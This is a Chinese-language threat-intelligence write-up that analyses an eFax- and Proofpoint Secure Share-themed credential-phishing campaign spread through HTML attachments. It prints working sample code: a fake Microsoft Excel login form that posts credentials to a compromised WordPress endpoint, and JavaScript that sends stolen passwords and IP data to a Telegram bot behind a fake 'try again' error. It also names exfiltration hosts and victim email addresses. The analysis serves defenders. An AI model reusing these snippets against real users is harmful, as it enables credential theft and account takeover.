# [事件] 伪造企业电子传真 eFax 通知与 HTML 附件本地渲染模糊扫描件诱导输入办公邮箱密码案

* **攻击类型**：密码框诱导（供应商邮件劫持 VEC + eFax/安全共享 HTML 附件本地渲染与多态混淆凭据钓鱼）
* **活跃时间与地区**：2024 年 11 月至 2026 年 5 月 · 北美公共部门/高校及全球企业办公邮箱（Proofpoint 披露超 80% 客户每月至少遭遇 1 次冒充可信供应商的邮件攻击，供应链数据泄露平均损失超 480 万美元，员工点击可信伙伴邮件中钓鱼链接的概率高出 3 倍，约 1/7 的点击发生在邮件送达后 60 秒内；本次追踪的定向 eFax 链接在全球范围内仅投递给不足 40 个账号）
* **涉事软件与样本**：
  * **伪装服务与品牌**：eFax 电子传真通知、Proofpoint Secure Share、Microsoft / Microsoft 365、Microsoft Excel、Adobe PDF
  * **涉案文件与外链节点**：`Secureproofpoint[.]html[.]`、高校营销教授被盗邮箱与第三方代发节点、合法文件共享托管站跳板、钓鱼域名 `hxxp://silentcoderslimahuruf[.]primeaco[.]com[.]br/`（共享主机 IP `216[.]172[.]172[.]168`，Cofense Triage YARA 规则 `PM_Intel_CredPhish_283847`）
  * **关联本地样本（4 份已归档）**：
    * `5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68`（`tmpCA68.HtM`，118,823 B，外传失陷 WordPress 站点 `reciclatgestamayo[.]com/wp-includes/blocks/tag-cloud/man/bizwwi[.]php` 与图床 `i[.]gyazo[.]com`）
    * `db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f`（`INVOICE.HTML`，72,367 B，AES 解密 + `api[.]ipify[.]org` / `ip-api[.]com` + 硬编码 Telegram Bot 外传通道 `chat_id = "6282995933"`）
    * `77f91d200d7ad4f237fa69968853a63f657b961be3d6081b02f61e2ebd127553`（605,532 B，反 WebDriver/Phantom/Burp 与反调试自毁加载壳）
    * `15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b`（5,290 B，参数化远程阶段轮询加载器 `cdn-api-tokengenerator[.]us[.]com`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：供应商邮箱劫持或伪造催办通知投递 HTML 附件

* **行为序列与强迫交互**：
  1. **分支 A（Proofpoint 2024-11 公共部门 VEC + eFax 传真诱饵）**：攻击者首先攻陷某公立大学一名市场营销学教授的邮箱（供应商邮件劫持，Vendor Email Compromise），筛选教授收件箱中曾有过往来通信记录的政府机构职员作为目标；随后借第三方代发通道以该教授名义发送高度风格化的伪造 eFax 电子传真通知邮件，将所有目标受害者隐藏在 Bcc 密送栏，内附虚假 PDF 缩略图、上下文细节及指向合法知名文件共享网站的链接，成功绕过受害机构原生 Microsoft 365 邮件安全工具及 API 检测工具。
  2. **分支 B（Cofense 恶意 HTML 附件钓鱼）**：攻击者向 Microsoft 企业用户发送主题为 `"Reminder for..."` 的催办邮件，制造此前可能遗漏重要事项的紧迫感，并随信附带伪装为企业安全文件交换服务 Proofpoint Secure Share 的 HTML 附件 `Secureproofpoint[.]html[.]`，借本地附件形态绕过 Microsoft 邮件网关。

* **真实诱骗原话 / 界面文案**：

> **【邮件主题与伪装投递原话】**
> * `"Reminder for..."`（“关于……的提醒”，Cofense 披露邮件主题，利用紧迫感诱导打开附件）
>
> **【原文转述话术（Proofpoint 2024-11）】**
> * 攻击者以公立大学市场营销教授名义通过第三方发件人发送高度风格化的伪造 eFax 电子传真到达通知，邮件附带虚假 PDF 图片与业务上下文信息，引导点击链接查看传真文档。

#### 阶段 2：本地打开 HTML 附件或点击合法云盘跳板展开模糊预览背景

* **行为序列与强迫交互**：
  1. **合法共享站二次跳板（Proofpoint 分支）**：受害者点击邮件内链接后，先到达托管在合法文件共享网站的中转页，页面内嵌第二个指向微软仿冒域名的恶意 URL，引导点击以查看所谓“完整 PDF 文档”。
  2. **本地 HTML `atob()` 拼装重定向（Cofense 分支）**：员工双击打开 `Secureproofpoint[.]html[.]` 后，内嵌 JavaScript 解码 Base64 子域字符串 `encdStr`（解码为 `primeaco[.]com[.]br`）并拼接预置收件人标识变量 `emma`，通过 `window.location.href` 自动跳转至 `hxxp://SILENTCODERSLIMAHURUF[.]primeaco[.]com[.]br/<收件人姓名或标识>`。
  3. **模糊扫描件背景与前导点击卡片（关联本地实样 `5102722b` / `db7d62a6`）**：脱机 HTML 在本地浏览器渲染出带 `filter: blur(2px)` 模糊滤镜的商业文档/发票背景图像（如 `i[.]gyazo[.]com` 图床承载的扫描件或模糊 `$2,500.00` 账单底图），同时部分加载器前置 `"Secure Document Viewer"` 点击跳板以规避无交互静态扫描。

* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Proofpoint 2024-11）】**
> * 跳转至托管网页后，页面展示另一条链接，要求受害者先完成登录操作方可打开“完整 PDF 文档”（`"full PDF document"`）。
>
> **【典型本地 HTML 前置点击诱饵（本机实拍参考界面）】**
> * `"Secure Document Viewer"` / `"Click here to view document"` / `"(Mobile device detected)"` / `"Protected content - Do not distribute"`（“安全文档查看器 / 点击此处查看文档 / 检测到移动设备 / 受保护内容 - 请勿分发”）

![阶段 2 实景（本机实拍参考界面）：脱机 HTML 附件常用 Secure Document Viewer 虚线前置跳板页，诱使受害者点击按钮解锁二阶段界面](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 3：高仿微软账号选择与预填邮箱密码框强迫交互

* **行为序列与强迫交互**：
  1. **高仿 Microsoft「选择账号」与登录页（Cofense 分支）**：重定向落地后，页面首先高仿 Microsoft 经典的 `"Pick an Account"` 账号选择界面，将已在脚本中预设的受害者邮箱展示为可点击账号卡片，营造单点登录已自动识别身份的信任错觉；受害者点击自身账号后立即展开密码输入页。
  2. **模糊背景叠加预填邮箱密码模态框（关联本地实样 `5102722b` & `db7d62a6`）**：
     * 在 `5102722b`（`tmpCA68.HtM`）中，页面在模糊背景之上自动弹出高仿 Microsoft Excel 登录模态框（`display: block`），`email` 输入框直接硬编码预填受害者邮箱 `urs.lustenberger@lgpartner.ch`，密码框设置 `autofocus required` 自动获取焦点，提示需验证企业邮箱凭据方能查看文档。
     * 在 `db7d62a6`（`INVOICE.HTML`）中，客户端运行 `CryptoJS.AES.decrypt` 解密并通过 `document.write` 向 DOM 动态注入模糊发票底图与 `"ADOBE PDF — SIGN IN TO VIEW DOCUMENT"` 模态框，自动将 `mars@mv.ru` 填入邮箱框。
     * 针对密码输入，`db7d62a6` 还内置**首次提交故意报错重输机制**（`count < 1` 时外传首次输入的密码，延时 1.5 秒清空密码框并提示 `"Password error try again."`，迫使受害者再次核对并输入真实密码）。

* **真实诱骗原话 / 界面文案**：

> **【高仿微软与文档解锁模态框实拍原话（本地实样 `5102722b` & `db7d62a6`）】**
> * `"Protected from unauthorized access: Sign in with correct email credentials to view Document."` / `"Enter Password"` / `"View File"`（实样 `5102722b`：“受未授权访问保护：请使用正确的邮箱凭据登录以查看文档 / 输入密码 / 查看文件”）
> * `"Adobe PDF — SIGN IN TO VIEW DOCUMENT"` / `"Password"` / `"View Document"` / `"Password error try again."` / `"Email can't be empty! please try again."` / `"Password too short! please try again."`（实样 `db7d62a6`：“Adobe PDF — 登录以查看文档 / 密码错误，请重试”）

![阶段 3 实景（本机实拍）：实样 5102722b 浏览器打开后在灰色遮罩上弹出伪装 Microsoft Excel 文档保护框，预填企业邮箱并诱导输入密码](../../assets/samples/web/5102722bb679_offline_browser.png)

![阶段 3 实景（本机实拍）：实样 db7d62a6 运行期 AES 解密后渲染模糊发票背景与 Adobe PDF 登录框（预填 mars@mv.ru）](../../assets/samples/web/db7d62a6f2ef_offline_browser.png)

#### 阶段 4：办公凭据外传、IP 富化回传与账户接管

* **行为序列与强迫交互**：
  1. **即时提交凭据至被黑 WordPress 或 Telegram Bot**：
     * 在 `5102722b` 中，点击 `"View File"` 后，`<form method="POST">` 直接将受害者企业邮箱与明文密码提交至被黑的西班牙合法站点 WordPress 核心目录深处 `https://www.reciclatgestamayo.com/wp-includes/blocks/tag-cloud/man/bizwwi.php`。
     * 在 `db7d62a6` 中，提交密码后页面先经 `api.ipify.org?format=json` 获取受害者公网 IP，拼接 `https://ip-api.com/${IP}` 与 `navigator.userAgent`，将带 `****EXCEL LOGS {Login Access}****` / `****PAYMENT INVOICE LOgs {Login Access}****` 标题的完整窃密日志 POST 至硬编码 Telegram Bot API（`https://api.telegram.org/bot.../sendMessage`），并在 2 秒后尝试跳转至本地 PDF 路径 `file:///C:/Users/USER/Downloads/Invoice_FAC_0031.pdf` 掩人耳目。
  2. **接管公共部门/企业账户**：在 Proofpoint 与 Cofense 案例中，攻击者获取凭据后即可全面接管受害政府雇员或企业员工邮箱账号与敏感业务数据，并可进一步复用该失陷邮箱向其通信录联系人发起下一轮供应链钓鱼。

* **真实诱骗原话 / 界面文案**：本阶段以后台数据外传及账号接管为主，原文未披露额外面向用户的诱骗话术。

---

### 真实样本静态逆向与代码对抗特征

#### 1. Cofense 披露的 `Secureproofpoint[.]html[.]` 重定向特征
* HTML 附件内嵌 Base64 编码子域变量 `encdStr`（解码为 `primeaco[.]com[.]br`）与收件人邮箱字符串变量 `emma`，通过 `atob(encdStr)` 与链式变量拼接构造 `hxxp://SILENTCODERSLIMAHURUF[.]primeaco[.]com[.]br/<目标标识>`，最终以 `window.location.href` 刷新跳转。

#### 2. 本地落盘实样字节级逆向实证
* **实样 1：`5102722bb679...htm`（`tmpCA68.HtM`，118,823 字节，软连字符 `&shy;` + 十进制 HTML 实体拆分绕过）**
  * 利用 `&#...;` 十进制实体编码整段英文诱导文案与按钮文本，并在 `Password` 占位符内部插入不可见软连字符 `&shy;`（`U+00AD`），使浏览器正常渲染为 `"Enter Password"`，而未执行实体解码与软连字符归一化的静态正则引擎完全失效；同时禁用页面复制、剪切与右键菜单（`oncopy="return false" oncontextmenu="return false"`），背景引用 `i.gyazo.com` 并施加 `filter: blur(2px)`：
```html
<body oncopy="return false" oncut="return false" onpaste="return true" oncontextmenu="return false" unselectable="on">
  <header style="position: relative; height: 100vh; overflow: hidden;">
    <div style="... background-image: url('https://i.gyazo.com/d3a1f36450ca824d55e587c68a65de6d.png'); filter: blur(2px); z-index: -1;"></div>
    <div id="id01" class="modal" style="display: block;">
      ...
      &#80;&#114;&#111;&#116;&#101;&#99;&#116;&#101;&#100;&#32;&#102;&#114;&#111;&#109;&#32;...
      <form method="POST" id="myform" action="https://www.reciclatgestamayo.com/wp-includes/blocks/tag-cloud/man/bizwwi.php" >
        <input id=did class=validate[required] type=email size=1 value=urs.lustenberger@lgpartner.ch name=email required="" autocomplete="off"
          placeholder="&#69;&#110;&#116;&#101;&#114;&#32;&#69;&#109;&#97;&#105;&#108;&#32;"><br>
        <input id=didd class=validate[required] size=1 type=password name=password
          placeholder="&#69;&#110;&#116;&#101;&#114;&#32;P&shy;as&shy;sw&shy;ord" autofocus required=""><br>
        <button type="submit" id="submit-btn"><b>&#86;&#105;&#101;&#119;&#32;&#70;&#105;&#108;&#101;</b></button>
      </form>
```

* **实样 2：`db7d62a6f2ef...js`（`INVOICE.HTML`，72,367 字节，AES 客户端解密 DOM + 双次输密陷阱 + Telegram Bot 外传）**
  * 源码以 `</script><html>` 畸形闭合开头，尾部加载硬编码密钥 `8525965283890` 与 IV `4842043763` 执行 `CryptoJS.AES.decrypt` 并经 `document.write` 注入真实页面；内置 `count < 1` 首次强迫报错逻辑与 `api.ipify.org` IP 富化，直连 Telegram Bot 外传：
```javascript
if (pswd.length > 5 && count < 1) {
    var IP = document.getElementById('gfg').textContent;
    var message = `****EXCEL LOGS {Login Access}****\r\nEmail: mars@mv.ru\r\nPassword: ${pswd}\r\nIP: https://ip-api.com/${IP}\r\nUser-Agent: ${navigator.userAgent}\r\n************`;
    $.ajax({
        "async": true, "crossDomain": true,
        "url": "https://api.telegram.org/bot" + token + "/sendMessage",
        "method": "POST", "headers": {"Content-Type": "application/json", "cache-control": "no-cache"},
        "data": JSON.stringify({"chat_id": chat_id, "text": message})
    }).done();
    setTimeout(() => {document.getElementById("Editbox3").value = ""; document.getElementById("errtxt").innerHTML = "Password error try again."}, 1500)
    setTimeout(() => {document.getElementById("errtxt").innerHTML = ""; count++}, 5000)
}
// 尾部运行时 AES 解密注入真实诱饵 DOM
let keyWA = CryptoJS.enc.Utf8.parse("8525965283890");
let ivWA = CryptoJS.enc.Utf8.parse("4842043763");
let decrypted = CryptoJS.AES.decrypt(ciphertextCP, keyWA, { iv: ivWA });
document.write(decrypted.toString(CryptoJS.enc.Utf8));
```

* **实样 3：`77f91d200d7a...html`（605,532 字节，反自动化/反 Burp 检测壳 + XOR 解密器）**
  * 首层拼接 `tg = 'ev'+'al'` 与 `dq = ['a','t','o','b'].join('')` 获取 `globalThis.eval/atob` 执行反分析检测：若命中 `navigator.webdriver`、`window.callPhantom`、`window._phantom` 或 `UA` 含 `"Burp"` 则立即跳转 `about:blank`；屏蔽 F12 与 `Ctrl+Shift+I/C/J`、`Ctrl+U` 等快捷键，并用 `debugger` 计时差检测（>100ms）触发跳转 `https://alibaba.com`，随后以 `ejGTLYkUkV()`（Base64 解码 + 密钥异或）解密二阶段载荷。

* **实样 4：`15137ac0af55...html`（5,290 字节，参数化远程阶段轮询加载器）**
  * 无可见正文的加载器脚本：默认对接 `https://cdn-api-tokengenerator.us.com`（支持查询参数 `?apiBase=` 动态覆盖），提取 `visitor_key/vk`、`channelCode/channel/c` 及 iOS 版本指纹（`IOS x.y`），先向 `/api/track` 上报设备信息，再通过 XHR 指数退避轮询 `/api/gs_state` 与 `/api/pe_ok`，并在 `pageshow(persisted)` 时自动恢复轮询。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Preventing Vendor Email Compromise and Advanced Phishing (eFax Lures) - Proofpoint](https://www.proofpoint.com/us/blog/email-and-cloud-threats/preventing-vendor-email-compromise-advanced-phishing)
  * [Phishing Attack Targets Microsoft Users Via HTML Attachment - Cofense](https://cofense.com/blog/phishing-attack-targets-microsoft-users-via-html-attachment)
* **真实下载样本**：
  * `5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68`（[MalwareBazaar](https://bazaar.abuse.ch/sample/5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SoftHyphen-Entity-HTML-Phish_5102722bb679_5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SoftHyphen-Entity-HTML-Phish_5102722bb679241d.htm`）
  * `db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f`（[MalwareBazaar](https://bazaar.abuse.ch/sample/db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/InvoiceAES-TelegramPhish_db7d62a6f2ef_db7d62a6f2efa57163ff7380ff561ca89b32a86c9da12904779d5acd93afbe4f.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/InvoiceAES-TelegramPhish_db7d62a6f2efa571.js`）
  * `77f91d200d7ad4f237fa69968853a63f657b961be3d6081b02f61e2ebd127553`（[MalwareBazaar](https://bazaar.abuse.ch/sample/77f91d200d7ad4f237fa69968853a63f657b961be3d6081b02f61e2ebd127553/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/AntiSandbox-AlibabaPhish_77f91d200d7a_77f91d200d7ad4f237fa69968853a63f657b961be3d6081b02f61e2ebd127553.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/AntiSandbox-AlibabaPhish_77f91d200d7ad4f2.html`）
  * `15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b`（[MalwareBazaar](https://bazaar.abuse.ch/sample/15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/BlobSmuggle-TokenGen_15137ac0af55_15137ac0af552c3e8cbfef4f520f761685146561abaa8b63c587985c44e6b90b.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/BlobSmuggle-TokenGen_15137ac0af552c3e.html`）
